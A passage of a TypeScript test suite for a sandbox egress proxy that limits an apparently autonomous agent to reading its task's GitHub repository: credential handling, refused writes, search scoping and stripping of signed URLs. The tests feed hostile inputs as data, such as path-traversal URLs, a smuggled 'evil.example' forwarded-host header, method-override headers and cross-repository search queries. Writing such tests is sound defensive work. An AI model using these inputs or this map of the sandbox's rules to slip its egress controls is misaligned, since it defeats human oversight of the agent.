    const { send, recorded } = await proxyFor({ repository: "acme/demo", verdicts: [{ state: "allow", reason: "" }] });
    await push(send);
    await push(send);
    const [first, second] = await recorded("authorize");
    expect(first.requestId).not.toBe(second.requestId);
  });

  it("does not forward a push that was denied or that it cannot read", async () => {
    const denied = await proxyFor({ repository: "acme/demo", verdicts: [{ state: "deny", reason: "not on main" }] });
    const response = await push(denied.send);
    expect(response.status).toBe(403);
    expect(await response.text()).toContain("not on main");

    const unreadable = await proxyFor({ repository: "acme/demo", verdicts: [{ state: "allow", reason: "" }] });
    expect((await push(unreadable.send, "acme/demo", "garbage")).status).toBe(403);
    expect(await unreadable.recorded("authorize")).toHaveLength(0);
    expect(forwarded).toHaveLength(0);
  });
});

describe("GitHub's API over the proxy", () => {
  const issues = "https://api.github.com/repos/acme/demo/issues?state=all&per_page=100";
  const search = (q: string, more = "") => `https://api.github.com/search/issues?q=${encodeURIComponent(q)}${more}`;
  const found = (repo: string, number: number) => ({ number, title: `t${number}`, repository_url: `https://api.github.com/repos/${repo}` });

  it("recognises reads of one repository and the search of issues, and nothing else", () => {
    const api = (path: string, method = "GET") => classifyApi(new URL(`https://api.github.com${path}`), method);
    expect(api("/repos/acme/demo")).toEqual({ repo: "acme/demo" });
    expect(api("/repos/Acme/Demo/issues/7/comments", "HEAD")).toEqual({ repo: "Acme/Demo" });
    expect(api("/repos/acme/demo/compare/main...topic")).toEqual({ repo: "acme/demo" });
    expect(api("/search/issues")).toEqual({ search: true });
    for (const method of ["POST", "PATCH", "PUT", "DELETE", "OPTIONS"]) expect(api("/repos/acme/demo/issues", method)).toBeUndefined();
    for (const path of ["/", "/user", "/graphql", "/repos/acme", "/repos/../demo/issues", "/repos/acme/../issues", "/repos/acme/demo%2f..%2fsecret/issues", "/repos/acme/demo/contents/a%2e%2e/b", "/repos/acme/demo//issues", "/search/code", "/search/issues/x", "/app/installations/1/access_tokens", "/orgs/acme/repos"])
      expect(api(path), path).toBeUndefined();
    // The other side of a comparison named in another repository is a read of that one.
    for (const path of ["/repos/acme/demo/compare/main...someone:topic", "/repos/acme/demo/compare/main...someone%3Atopic", "/repos/acme/demo/compare/someone:demo:main...topic", "/repos/acme/demo/Compare/main...someone:topic"]) expect(api(path), path).toBeUndefined();
  });

  it("reads the task's own repository with a credential that can only read, and with headers made here", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo" });
    expect(await (await send(issues, { headers: { authorization: "Bearer guessed", cookie: "session=1", accept: "application/vnd.github+json", "x-github-api-version": "2022-11-28", "if-none-match": '"abc"', "x-http-method-override": "POST", "x-forwarded-host": "evil.example", "user-agent": "curl/8" } })).text()).toBe("upstream ok");
    expect(forwarded).toHaveLength(1);
    expect(forwarded[0]).toMatchObject({ url: issues, method: "GET", redirect: "manual" });
    expect(Object.fromEntries(forwarded[0].headers)).toEqual({ authorization: "Bearer test-read-token", accept: "application/vnd.github+json", "x-github-api-version": "2022-11-28", "if-none-match": '"abc"', "user-agent": "always-on-agent" });
    expect(await recorded("noteGithubRead")).toEqual([{ kind: "other", status: 200 }]);
  });

  it("reads it with no credential at all where the task is lent none", async () => {
    const { send } = await proxyFor({ repository: "acme/demo", unlent: true, noPublicToken: true });
    await send(issues, { headers: { authorization: "Bearer guessed" } });
    expect(forwarded[0].headers.get("authorization")).toBeNull();
  });

  it("reads what anyone may read with a credential that is allowed nothing, where it is lent none by right, and the rest with none", async () => {
    const { send } = await proxyFor({ repository: "acme/demo", unlent: true });
    const read = async (url: string) => (await send(url), forwarded.at(-1)!.headers.get("authorization"));
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    expect(await read("https://api.github.com/search/issues?q=dst")).toBe("Bearer test-public-token");
    for (const path of ["issues?state=all", "issues/7", "issues/7/comments", "issues/comments", "issues/comments/55", "pulls", "pulls/3", "pulls/3/comments", "pulls/comments", "Issues/7"]) expect(await read(`https://api.github.com/repos/acme/demo/${path}`), path).toBe("Bearer test-public-token");
    // Its files, who works on it, what it is: only by right. As anyone would see them.
    for (const path of ["contents/README.md", "collaborators", "", "commits", "commits/main", "compare/main...topic", "issuesx", "pulls-and-more"]) expect(await read(`https://api.github.com/repos/acme/demo${path ? `/${path}` : ""}`), path).toBeNull();
    // Nor anything else under them: only what is named. Nor a listing narrowed by anything but the plain ways.
    for (const path of ["issues/7/timeline", "issues/7/events", "issues/events", "issues/7/issue-field-values", "issues/7/labels", "issues/7/reactions", "issues/7/comments/9", "pulls/3/files", "pulls/3/reviews", "pulls/3/commits", "issues/x", "issues?state=open&field=priority", "pulls?custom=1"]) expect(await read(`https://api.github.com/repos/acme/demo/${path}`), path).toBeNull();
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    expect(await read("https://api.github.com/search/issues?q=dst&fields=x")).toBeNull();
    // What only some may see of an issue is taken out of what is read that way, in a listing, in one issue and in a search.
    const json = { headers: { "content-type": "application/json; charset=utf-8" } };
    answers.push(() => Response.json([{ number: 7, title: "t", issue_field_values: [{ name: "priority", value: "secret" }], user: { login: "a" } }], json));
    expect(await (await send("https://api.github.com/repos/acme/demo/issues?state=all")).json()).toEqual([{ number: 7, title: "t", user: { login: "a" } }]);
    answers.push(() => Response.json({ number: 7, issue_field_values: [{ value: "secret" }], sub: { issue_fields: 1, kept: 2 } }, json));
    expect(await (await send("https://api.github.com/repos/acme/demo/issues/7")).json()).toEqual({ number: 7, sub: { kept: 2 } });
    answers.push(() => Response.json({ total_count: 1, incomplete_results: false, items: [{ number: 7, repository_url: "https://api.github.com/repos/acme/demo", issue_field_values: [{ value: "secret" }] }] }));
    expect(JSON.stringify(await (await send("https://api.github.com/search/issues?q=dst")).json())).not.toContain("secret");
    // An answer that is not a description that can be gone through is not passed on as it is.
    const noted = await proxyFor({ repository: "acme/demo", unlent: true });
    answers.push(() => new Response("raw", { headers: { "content-type": "text/plain" } }));
    expect((await noted.send("https://api.github.com/repos/acme/demo/issues/7")).status).toBe(502);
    expect(await noted.recorded("noteGithubRead")).toEqual([{ kind: "other", status: 502 }]);
    // The same where it breaks off on its way after its headers have come: told, and counted once.
    answers.push(() => new Response(new ReadableStream({ start: (controller) => (controller.enqueue(new TextEncoder().encode("ra")), controller.error(new Error("reset"))) }), { headers: { "content-type": "text/plain" } }));
    expect((await noted.send("https://api.github.com/repos/acme/demo/issues/7")).status).toBe(502);
    expect(await noted.recorded("noteGithubRead")).toEqual([{ kind: "other", status: 502 }, { kind: "other", status: 502 }]);
    // Asked for in another form than a description (a pull request as its diff): read as a stranger would, and passed on as it is.
    for (const accept of ["application/vnd.github.diff", "application/vnd.github.patch", "text/html", "application/vnd.github+json, application/vnd.github.diff"]) {
      answers.push(() => new Response("diff --git a/x b/x", { headers: { "content-type": "application/vnd.github.diff" } }));
      const answer = await send("https://api.github.com/repos/acme/demo/pulls/3", { headers: { accept } });
      expect(forwarded.at(-1)!.headers.get("authorization"), accept).toBeNull();
      expect(await answer.text()).toBe("diff --git a/x b/x");
    }
    for (const accept of ["application/vnd.github+json", "application/json", "*/*", "application/vnd.github.raw+json; charset=utf-8", "application/vnd.github.v3+json"]) {
      answers.push(() => Response.json({ number: 3 }, json));
      await send("https://api.github.com/repos/acme/demo/pulls/3", { headers: { accept } });
      expect(forwarded.at(-1)!.headers.get("authorization"), accept).toBe("Bearer test-public-token");
    }
    // Lent one by right, it is that one for everything, and what it is given is passed on whole.
    const lent = await proxyFor({ repository: "acme/demo" });
    await lent.send(issues);
    expect(forwarded.at(-1)!.headers.get("authorization")).toBe("Bearer test-read-token");
    answers.push(() => Response.json([{ number: 7, issue_field_values: [{ value: "theirs to see" }] }], json));
    expect(JSON.stringify(await (await lent.send("https://api.github.com/repos/acme/demo/issues/7/timeline")).json())).toContain("theirs to see");
    // Turned away as the installation: asked again as a stranger, and that is the answer the task gets.
    const refused = await proxyFor({ repository: "acme/demo", unlent: true });
    for (const status of [403, 401, 422]) {
      const before = forwarded.length;
      answers.push(() => Response.json({ message: "Resource not accessible by integration" }, { status, headers: { "x-ratelimit-limit": "5000", "x-ratelimit-remaining": "4990" } }));
      answers.push(() => Response.json({ message: "Not Found" }, { status: 404, headers: { "x-ratelimit-limit": "60", "x-ratelimit-remaining": "59" } }));
      const answer = await refused.send(issues);
      expect(answer.status).toBe(404);
      expect(answer.headers.get("x-ratelimit-limit")).toBe("60");
      expect(await answer.text()).not.toContain("integration");
      expect(forwarded.slice(before).map((each) => each.headers.get("authorization"))).toEqual(["Bearer test-public-token", null]);
    }
    // What a stranger then gets is passed on as a stranger's: whatever it is, with nothing taken out of it.
    answers.push(() => Response.json({ message: "Resource not accessible by integration" }, { status: 403, headers: { "x-ratelimit-remaining": "4990" } }));
    answers.push(() => new Response("as it is", { headers: { "content-type": "text/plain" } }));
    expect(await (await refused.send(issues)).text()).toBe("as it is");
    // Not there, said to the credential: that is what a stranger is told too, and it is not asked again.
    const once404 = forwarded.length;
    answers.push(() => Response.json({ message: "Not Found" }, { status: 404, headers: { "x-ratelimit-remaining": "4990" } }));
    expect((await refused.send("https://api.github.com/repos/acme/demo/issues/999999")).status).toBe(404);
    expect(forwarded).toHaveLength(once404 + 1);
    // Told to slow down is told as that, and not asked again: by the allowance being used up, by a time to wait, or only in words (with allowance left and no time named).
    const before = forwarded.length;
    answers.push(() => Response.json({ message: "API rate limit exceeded" }, { status: 403, headers: { "x-ratelimit-remaining": "0" } }));
    expect((await refused.send(issues)).status).toBe(403);
    answers.push(() => Response.json({ message: "You have exceeded a secondary rate limit. Please wait a few minutes before you try again." }, { status: 403, headers: { "x-ratelimit-remaining": "4990" } }));
    const secondary = await refused.send(issues);
    expect(secondary.status).toBe(403);
    expect(((await secondary.json()) as { message: string }).message).toContain("secondary rate limit");
    answers.push(() => Response.json({ message: "wait" }, { status: 403, headers: { "retry-after": "60", "x-ratelimit-remaining": "10" } }));
    expect((await refused.send(issues)).headers.get("retry-after")).toBe("60");
    expect(forwarded).toHaveLength(before + 3);
    // Turned away with no words to say why (none sent, or they could not be read): left at that, and asked once only.
    const once = forwarded.length;
    answers.push(() => new Response(null, { status: 403, headers: { "x-ratelimit-remaining": "4990" } }));
    expect((await refused.send(issues)).status).toBe(403);
    answers.push(() => new Response(new ReadableStream({ start: (controller) => controller.error(new Error("reset")) }), { status: 403, headers: { "x-ratelimit-remaining": "4990" } }));
    expect((await refused.send(issues)).status).toBe(403);
    expect(forwarded).toHaveLength(once + 2);
    // Asked for by its headers alone, it is asked as a stranger from the start: once, with no credential.
    answers.push(() => new Response(null, { status: 403, headers: { "x-ratelimit-remaining": "4990" } }));
    expect((await refused.send(issues, { method: "HEAD" })).status).toBe(403);
    expect(forwarded.slice(once + 2).map((each) => [each.method, each.headers.get("authorization")])).toEqual([["HEAD", null]]);
    // By right, a refusal is what it is: nothing is asked a second time.
    answers.push(() => Response.json({ message: "Resource not accessible by integration" }, { status: 403 }));
    expect((await lent.send(issues)).status).toBe(403);
    expect(forwarded).toHaveLength(before + 7);
    // Such a one cannot be had: read with none, as it would have been. Not a failure.
    const none = await proxyFor({ repository: "acme/demo", unlent: true, noPublicToken: true });
    expect((await none.send(issues)).status).toBe(200);
    expect(forwarded.at(-1)!.headers.get("authorization")).toBeNull();
  });

  it("writes nothing, and reads no other repository nor anything else there", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo" });
    expect((await send("https://api.github.com/repos/acme/demo/issues", { method: "POST", body: "{}" })).status).toBe(403);
    expect((await send("https://api.github.com/repos/acme/demo/issues/1/comments", { method: "POST", body: "{}" })).status).toBe(403);
    expect((await send("https://api.github.com/graphql", { method: "POST", body: "{}" })).status).toBe(403);
    // Said why, and what to do instead (RFC #257 §8.2): writes go back through the agent; GraphQL is read as REST.
    const labels = await send("https://api.github.com/repos/acme/demo/issues/1/labels", { method: "POST", body: "{\"labels\":[\"bug\"]}" });
    expect(labels.status).toBe(403);
    expect(await labels.text()).toContain("say in your report exactly what should be written");
    expect(await (await send("https://api.github.com/graphql", { method: "POST", body: "{\"query\":\"mutation { addComment(input: {}) { clientMutationId } }\"}" })).text()).toContain("say in your report");
    expect((await send("https://api.github.com/repos/acme/other/issues")).status).toBe(403);
    expect((await send("https://api.github.com/user")).status).toBe(403);
    expect((await send("https://api.github.com:8443/repos/acme/demo/issues")).status).toBe(403);
    expect((await send("http://api.github.com/repos/acme/demo/issues")).status).toBe(403);
    expect((await send("https://api.github.com/repos/acme/demo/compare/main...someone:topic")).status).toBe(403);
    expect(forwarded).toHaveLength(0);
    expect(await recorded("observe")).toHaveLength(10);
    // A task with no repository reads none.
    const bare = await proxyFor({});
    expect((await bare.send(issues)).status).toBe(403);
    expect((await bare.send(search("bug"))).status).toBe(403);
    expect(forwarded).toHaveLength(0);
  });

  it("never counts a search made through GraphQL as having looked: only the REST search is evidence that something is not there", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo" });
    // As gh issue list --search asks it: a GraphQL search, complete and empty as GitHub answers it.
    const asked = { query: "query($q: String!) { search(query: $q, type: ISSUE, first: 30) { issueCount nodes { ... on Issue { number } } } }", variables: { q: "repo:acme/demo dup" } };
    expect((await send("https://api.github.com/graphql", { method: "POST", body: JSON.stringify(asked) })).status).toBe(200);
    expect(await recorded("noteGithubRead")).toEqual([]);
    // As gh 2.23.0's gh search prs --repo asks it (its own REST URL, with the type filter it adds): the REST search, counted, of what it asked.
    answers.push(() => Response.json({ total_count: 1, incomplete_results: false, items: [{ number: 260, pull_request: {}, repository_url: "https://api.github.com/repos/acme/demo" }] }));
    expect((await send("https://api.github.com/search/issues?page=1&per_page=30&q=dup+repo%3Aacme%2Fdemo+type%3Apr")).status).toBe(200);
    const sent = new URL(forwarded.at(-1)!.url);
    expect(sent.searchParams.get("q")).toContain("type:pr");
    expect((await recorded("noteGithubRead")).map((each: any) => each.kind)).toEqual(["search"]);
  });

  it("with a person's own authorisation, turns a search that names no kind away as no search, with how to ask it", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo", personal: ["acme/demo"] } as any);
    const before = forwarded.length;
    // As gh search issues --include-prs asks it: no kind named.
    const both = await send("https://api.github.com/search/issues?page=1&per_page=30&q=dup+repo%3Aacme%2Fdemo");
    expect(both.status).toBe(400);
    expect(await both.text()).toContain("search issues and pull requests separately");
    expect(forwarded.length).toBe(before);
    expect(await recorded("noteGithubRead")).toEqual([expect.objectContaining({ status: 400, rejected: true })]);
    // Coarse: one plain kind and nothing that could mean another (the review's examples, and a quoted value).
    for (const q of ['dup type:"Issue report" repo:acme/demo', "dup is:issue OR is:pull-request repo:acme/demo", "dup is:issue NOT bug repo:acme/demo", "dup -is:pr repo:acme/demo", "dup is:issue type:pr repo:acme/demo"]) {
      const refused = await send(`https://api.github.com/search/issues?${new URLSearchParams({ q })}`);
      expect([q, refused.status]).toEqual([q, 400]);
    }
    expect(forwarded.length).toBe(before);
    expect((await recorded("noteGithubRead")).every((each: any) => each.rejected === true && each.status === 400)).toBe(true);
    // Each kind on its own goes through.
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    expect((await send("https://api.github.com/search/issues?page=1&per_page=30&q=dup+repo%3Aacme%2Fdemo+type%3Apr")).status).toBe(200);
    expect(forwarded.length).toBe(before + 1);
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    expect((await send(`https://api.github.com/search/issues?${new URLSearchParams({ q: "dup is:issue repo:acme/demo" })}`)).status).toBe(200);
    // As real gh 2.23.0 sends a label with spaces: with gh's own type:issue, sent; the same label with --include-prs (no real kind), refused; a label saying OR is a label.
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    expect((await send(`https://api.github.com/search/issues?${new URLSearchParams({ q: 'dup label:"uses is:pr filter" repo:acme/demo type:issue' })}`)).status).toBe(200);
    expect((await send(`https://api.github.com/search/issues?${new URLSearchParams({ q: 'dup label:"uses is:pr filter" repo:acme/demo' })}`)).status).toBe(400);
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    expect((await send(`https://api.github.com/search/issues?${new URLSearchParams({ q: 'dup label:"frontend OR backend" repo:acme/demo type:issue' })}`)).status).toBe(200);
    // gh 2.23.0 with --state: a state is not a kind. Its real URLs (GH_DEBUG=api of the 2.23.0 release), issues and pull requests, open and closed.
    for (const query of ["dup+repo%3Aacme%2Fdemo+state%3Aopen+type%3Aissue", "dup+repo%3Aacme%2Fdemo+state%3Aclosed+type%3Aissue", "dup+repo%3Aacme%2Fdemo+state%3Aopen+type%3Apr", "dup+repo%3Aacme%2Fdemo+state%3Aclosed+type%3Apr"]) {
      answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
      expect([query, (await send(`https://api.github.com/search/issues?page=1&per_page=30&q=${query}`)).status]).toEqual([query, 200]);
    }
    for (const q of ["dup is:open is:issue repo:acme/demo", "dup is:merged is:pr repo:acme/demo", "dup state:open reason:completed is:issue repo:acme/demo"]) {
      answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
      expect([q, (await send(`https://api.github.com/search/issues?${new URLSearchParams({ q })}`)).status]).toEqual([q, 200]);
    }
    // Still not: a state without a kind, or a negated state.
    expect((await send(`https://api.github.com/search/issues?${new URLSearchParams({ q: "dup is:open repo:acme/demo" })}`)).status).toBe(400);
    expect((await send(`https://api.github.com/search/issues?${new URLSearchParams({ q: "dup is:issue -is:open repo:acme/demo" })}`)).status).toBe(400);
    expect((await send(`https://api.github.com/search/issues?${new URLSearchParams({ q: "dup is:issue -state:open repo:acme/demo" })}`)).status).toBe(400);
    // A quoted value that reads like a kind is a value, not a second kind: one kind, sent.
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    expect((await send(`https://api.github.com/search/issues?${new URLSearchParams({ q: 'dup is:issue label:"is:pr" repo:acme/demo' })}`)).status).toBe(200);
    // And a quoted type: value is turned away (it is a type: qualifier, whatever it says).
    expect((await send(`https://api.github.com/search/issues?${new URLSearchParams({ q: 'dup is:issue type:"pr" repo:acme/demo' })}`)).status).toBe(400);
  });

  it("lets one GraphQL query through, only under the task's own installation token (the user's decision of 2026-12-03)", async () => {
    const { send } = await proxyFor({ repository: "acme/demo" });
    const query = { query: "query($n: Int!) { repository(owner: \"acme\", name: \"demo\") { issue(number: $n) { title } } }", variables: { n: 1 }, extra: "dropped" };
    const answer = await send("https://api.github.com/graphql", { method: "POST", headers: { authorization: "token provided-by-worker", "content-type": "application/json" }, body: JSON.stringify(query) });
    expect(answer.status).toBe(200);
    const sent = forwarded.at(-1)!;
    expect(sent.url).toBe("https://api.github.com/graphql");
    expect(sent.headers.get("authorization")).toBe("Bearer test-read-token");
    expect(JSON.parse(sent.body)).toEqual({ query: query.query, variables: { n: 1 } });
    const before = forwarded.length;
    // Never a mutation, never two operations, never what does not parse.
    for (const document of ["mutation { addComment(input: {}) { clientMutationId } }", "query A { viewer { login } } query B { viewer { id } }", "query { viewer { login }"]) {
      expect((await send("https://api.github.com/graphql", { method: "POST", body: JSON.stringify({ query: document }) })).status).toBe(403);
    }
    expect((await send("https://api.github.com/graphql", { method: "POST", body: "not json" })).status).toBe(400);
    expect(forwarded.length).toBe(before);
    // With no installation token of its own (lent none, or a person's): nothing, and never as no one.
    const none = await proxyFor({ repository: "acme/demo", unlent: true });
    const refused = await none.send("https://api.github.com/graphql", { method: "POST", body: JSON.stringify({ query: "{ viewer { login } }" }) });
    expect(refused.status).toBe(403);
    expect(await refused.text()).toContain("REST API");
    // Only to the one endpoint, as it is: nothing added to its address.
    expect((await send("https://api.github.com/graphql?x=1", { method: "POST", body: JSON.stringify({ query: "{ viewer { login } }" }) })).status).toBe(403);
    const personal = await proxyFor({ repository: "acme/demo", personal: ["acme/demo"] } as any);
    const local = await personal.send("https://api.github.com/graphql", { method: "POST", body: JSON.stringify({ query: "{ viewer { login } }" }) });
    expect(local.status).toBe(403);
    const error = await local.json() as { message: string };
    expect(error.message).toContain("Sandbox egress refused this request before contacting GitHub");
    expect(error.message).toContain("gh api repos/OWNER/REPO/pulls/N/reviews --paginate");
    expect(error.message).toContain("gh api repos/OWNER/REPO/pulls/N/files --paginate");
    expect(forwarded.length).toBe(before);
  });

  it("lets nothing through once the task has ended, also when it ends while a credential is asked for", async () => {
    const ended = await proxyFor({ repository: "acme/demo", ended: true });
    expect((await ended.send(issues)).status).toBe(403);
    // No credential is what a task that is lent none gets, and what one that has ended gets: the second is not read for anonymously.
    const ending = await proxyFor({ repository: "acme/demo", endsWhileLending: true });
    expect((await ending.send(issues)).status).toBe(403);
    expect(forwarded).toHaveLength(0);
  });

  it("does not pass on an address somewhere else that it is answered with", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo" });
    // An archive of a private repository: an address good for a while for whoever holds it.
    answers.push(() => new Response(null, { status: 302, headers: { location: "https://codeload.github.com/acme/demo/legacy.tar.gz/main?token=SIGNED" } }));
    const answer = await send("https://api.github.com/repos/acme/demo/tarball/main", { redirect: "manual" });
    expect(answer.status).toBe(403);
    expect(answer.headers.get("location")).toBeNull();
    expect(await answer.text()).not.toContain("SIGNED");
    // One to another place on the API itself (a repository that was renamed) is handed back for the guest to ask again.
    answers.push(() => new Response(null, { status: 301, headers: { location: "https://api.github.com/repositories/42/issues" } }));
    const moved = await send(issues, { redirect: "manual" });
    expect(moved.status).toBe(301);
    expect(moved.headers.get("location")).toBe("https://api.github.com/repositories/42/issues");
    // Which is then not a path it may read.
    expect((await send("https://api.github.com/repositories/42/issues")).status).toBe(403);
    expect(forwarded).toHaveLength(2);
    expect(await recorded("noteGithubRead")).toEqual([
      { kind: "other", status: 302 },
      { kind: "other", status: 301 },
    ]);
  });

  it("takes out of a file or a directory read with a credential the address it could be downloaded from", async () => {
    const { send } = await proxyFor({ repository: "acme/demo" });
    const signed = "https://raw.githubusercontent.com/acme/demo/main/a.txt?token=SIGNED";
    const json = { headers: { "content-type": "application/json; charset=utf-8" } };
    answers.push(() => Response.json({ name: "a.txt", content: "aGk=", download_url: signed }, json));
    expect(await (await send("https://api.github.com/repos/acme/demo/contents/a.txt?ref=main")).json()).toEqual({ name: "a.txt", content: "aGk=", download_url: null });
    answers.push(() => Response.json([{ name: "a.txt", download_url: signed }, { name: "dir", download_url: null }], json));
    expect(await (await send("https://api.github.com/repos/acme/demo/contents/")).json()).toEqual([{ name: "a.txt", download_url: null }, { name: "dir", download_url: null }]);
    answers.push(() => Response.json({ name: "README.md", download_url: signed }, json));
    expect(JSON.stringify(await (await send("https://api.github.com/repos/acme/demo/readme")).json())).not.toContain("SIGNED");
    // Asked for as the file itself: that is its content, passed on.
    answers.push(() => new Response("hi", { headers: { "content-type": "application/vnd.github.raw" } }));
    expect(await (await send("https://api.github.com/repos/acme/demo/contents/a.txt", { headers: { accept: "application/vnd.github.raw" } })).text()).toBe("hi");
    // A directory asked for as an object lists its files inside it; a licence has one too.
    answers.push(() => Response.json({ type: "dir", download_url: null, entries: [{ name: "a.txt", download_url: signed, _links: { self: "x" } }] }, json));
    expect(await (await send("https://api.github.com/repos/acme/demo/contents/", { headers: { accept: "application/vnd.github.object+json" } })).json()).toEqual({ type: "dir", download_url: null, entries: [{ name: "a.txt", download_url: null, _links: { self: "x" } }] });
    answers.push(() => Response.json({ name: "LICENSE", download_url: signed, license: { key: "mit" } }, json));
    expect(await (await send("https://api.github.com/repos/acme/demo/license")).json()).toEqual({ name: "LICENSE", download_url: null, license: { key: "mit" } });
    // The file itself, under GitHub's own name for "raw": plain text, and a file that is JSON with such a field of its own. Bytes, as they are.
    answers.push(() => new Response("hello, world\n", { headers: { "content-type": "application/vnd.github.raw+json; charset=utf-8" } }));
    expect(await (await send("https://api.github.com/repos/acme/demo/contents/a.txt", { headers: { accept: "application/vnd.github.raw+json" } })).text()).toBe("hello, world\n");
    answers.push(() => new Response('{"download_url":"kept, it is the file\'s own"}', { headers: { "content-type": "application/vnd.github.raw+json; charset=utf-8" } }));
    expect(await (await send("https://api.github.com/repos/acme/demo/contents/b.json", { headers: { accept: "application/vnd.github.raw+json" } })).text()).toBe('{"download_url":"kept, it is the file\'s own"}');
    // A description that cannot be read is told as that, and counted as that: not as a read that went well.
    const broken = await proxyFor({ repository: "acme/demo" });
    answers.push(() => new Response("{not json", json));
    expect((await broken.send("https://api.github.com/repos/acme/demo/contents/a.txt")).status).toBe(502);
    expect(await broken.recorded("noteGithubRead")).toEqual([{ kind: "other", status: 502 }]);
    // Nor one that breaks off while it is being read.
    answers.push(() => new Response(new ReadableStream({ start: (controller) => (controller.enqueue(new TextEncoder().encode('{"name":')), controller.error(new Error("reset"))) }), json));
    expect((await broken.send("https://api.github.com/repos/acme/demo/contents/a.txt")).status).toBe(502);
    expect(await broken.recorded("noteGithubRead")).toEqual([{ kind: "other", status: 502 }, { kind: "other", status: 502 }]);
    // Read with no credential it is what anyone is told.
    const open = await proxyFor({ repository: "acme/demo", unlent: true });
    answers.push(() => Response.json({ name: "a.txt", download_url: "https://raw.githubusercontent.com/acme/demo/main/a.txt" }, json));
    expect(((await (await open.send("https://api.github.com/repos/acme/demo/contents/a.txt")).json()) as { download_url: string }).download_url).toContain("raw.githubusercontent.com");
  });

  it("searches issues in the task's repository only, whatever the query names", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo" });
    const sent = async (q: string, more = "&per_page=50&sort=updated") => {
      answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
      await send(search(q, more));
      return new URL(forwarded.at(-1)!.url).searchParams;
    };
    expect((await sent("time zone is:issue")).get("q")).toBe("repo:acme/demo time zone is:issue");
    expect((await sent("time zone repo:acme/secret ORG:acme -user:someone is:issue")).get("q")).toBe("repo:acme/demo time zone is:issue");
    // "or", "not" and brackets: the repository is said of the whole of it.
    expect((await sent("dst OR timezone")).get("q")).toBe("repo:acme/demo (dst OR timezone)");
    expect((await sent("(dst OR timezone) is:open NOT reminder")).get("q")).toBe("repo:acme/demo ((dst OR timezone) is:open NOT reminder)");
    expect((await sent("(dst) OR (timezone)")).get("q")).toBe("repo:acme/demo ((dst) OR (timezone))");
    // The next page of such a search, as GitHub gives its address: the same query again, not wrapped once more.
    expect((await sent("repo:acme/demo (dst OR timezone)", "&page=2")).get("q")).toBe("repo:acme/demo (dst OR timezone)");
    expect((await sent("")).get("q")).toBe("repo:acme/demo");
    // Text in quotes is what is looked for, as it is: its brackets and its "repo:" are not the query's.
    expect((await sent('"panic("')).get("q")).toBe('repo:acme/demo "panic("');
    expect((await sent('"repo:acme/secret is mentioned" dst')).get("q")).toBe('repo:acme/demo "repo:acme/secret is mentioned" dst');
    expect((await sent('is:issue   label:"good  first issue"  repo:x/y')).get("q")).toBe('repo:acme/demo is:issue label:"good  first issue"');
    expect((await sent('"a) OR (b" OR timezone repo:x/y')).get("q")).toBe('repo:acme/demo ("a) OR (b" OR timezone)');
    const last = await sent("dst", "&per_page=50&sort=updated&advanced_search=false");
    expect(last.get("per_page")).toBe("50");
    expect(last.get("sort")).toBe("updated");
    // Brackets and "or" mean what they say only where this is asked for: always, whatever the guest sent.
    expect(last.getAll("advanced_search")).toEqual(["true"]);
    for (const each of forwarded) expect(new URL(each.url).searchParams.get("advanced_search")).toBe("true");
    expect(forwarded.at(-1)!.headers.get("authorization")).toBe("Bearer test-read-token");

    // What is no longer a query once the places it names are taken out is not sent as one.
    const before = forwarded.length;
    for (const q of ["dst OR repo:acme/secret", "repo:a/b OR timezone", "(org:acme) dst", "dst AND OR timezone", "dst NOT user:x", "(dst OR timezone", "dst) OR (timezone", "panic("]) expect((await send(search(q))).status, q).toBe(400);
    expect(forwarded).toHaveLength(before);
    expect((await recorded("noteGithubRead")).slice(-8)).toEqual(Array(8).fill({ kind: "search", status: 400, rejected: true }));
  });

  it("passes a search on whole where all of it is the repository's, page after page", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo" });
    answers.push(() => Response.json({ total_count: 3, incomplete_results: false, items: [found("acme/demo", 1), found("Acme/Demo", 2)] }, { headers: { link: '<https://api.github.com/search/issues?page=2>; rel="next"', "x-ratelimit-remaining": "9", "set-cookie": "a=b" } }));
    const first = await send(search("dst"));
    expect(await first.json()).toEqual({ total_count: 3, incomplete_results: false, items: [found("acme/demo", 1), found("Acme/Demo", 2)] });
    expect(first.headers.get("link")).toContain('rel="next"');
    expect(first.headers.get("x-ratelimit-remaining")).toBe("9");
    expect(first.headers.get("set-cookie")).toBeNull();
    answers.push(() => Response.json({ total_count: 3, incomplete_results: false, items: [found("acme/demo", 3)] }));
    expect(((await (await send(search("dst", "&page=2"))).json()) as { items: unknown[] }).items).toHaveLength(1);
    // A page past the last: empty, of a search that found three. Not "none found".
    answers.push(() => Response.json({ total_count: 3, incomplete_results: false, items: [] }));
    expect(((await (await send(search("dst", "&page=3"))).json()) as { items: unknown[] }).items).toHaveLength(0);
    // The same said of a first page: GitHub's count is not none, so neither is this.
    answers.push(() => Response.json({ total_count: 3, incomplete_results: false, items: [] }));
    await send(search("dst"));
    // And a later page of a search that did find nothing says nothing either.
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    await send(search("nothing like it", "&page=2"));
    // More found than GitHub gives of one search: said of that search, so that reading its pages is not taken for reading them all.
    answers.push(() => Response.json({ total_count: 1_500, incomplete_results: false, items: [found("acme/demo", 9)] }));
    await send(search("common word"));
    expect((await recorded("searchPage")).at(-1)).toMatchObject({ page: 1, cut: true });
    // None at all, known to be all there is: the first page, counted none by GitHub.
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false, items: [] }));
    expect(await (await send(search("nothing like it"))).json()).toEqual({ total_count: 0, incomplete_results: false, items: [] });
    // Which search each page was of, and which page: the same search for the pages of "dst", another for the other words.
    const pages = await recorded("searchPage");
